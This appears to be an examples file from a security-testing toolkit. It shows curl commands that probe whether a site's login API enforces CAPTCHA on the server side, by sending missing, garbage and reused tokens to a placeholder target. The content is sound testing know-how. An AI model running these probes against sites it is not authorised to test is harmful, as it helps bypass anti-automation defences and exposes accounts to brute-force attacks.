# captcha-bypass — Examples

Flow: POST /api/login with captcha token field `captchaToken`.

```bash
D=target.com
OUT=outputs/vulns/$D

# 1. get a token (register page response / captcha endpoint)
curl -s -c /tmp/cj "https://app.$D/register" | grep -oE 'captchaToken[^,]{0,80}' | head -2

# 2. call login WITHOUT the token
curl -s -w '\nno-token: %{http_code}\n' -X POST "https://app.$D/api/login" \
  -H 'Content-Type: application/json' -d '{"email":"you@test.com","password":"Passw0rd!"}'

# 3. garbage token
curl -s -w '\ngarbage-token: %{http_code}\n' -X POST "https://app.$D/api/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"you@test.com","password":"Passw0rd!","captchaToken":"AAAA"}'

# 4. reuse a valid token twice
TOKEN=$(curl -s -b /tmp/cj -c /tmp/cj "https://app.$D/api/captcha" | jq -r .token)
for i in 1 2; do
  curl -s -o /dev/null -w "reuse #$i: %{http_code}\n" -X POST "https://app.$D/api/login" \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"you@test.com\",\"password\":\"Passw0rd!\",\"captchaToken\":\"$TOKEN\"}"
done
```

Any 200/302 on the login without/with-reused token → server-side enforcement missing. Log to `captcha-leads.json` + `notes/`.
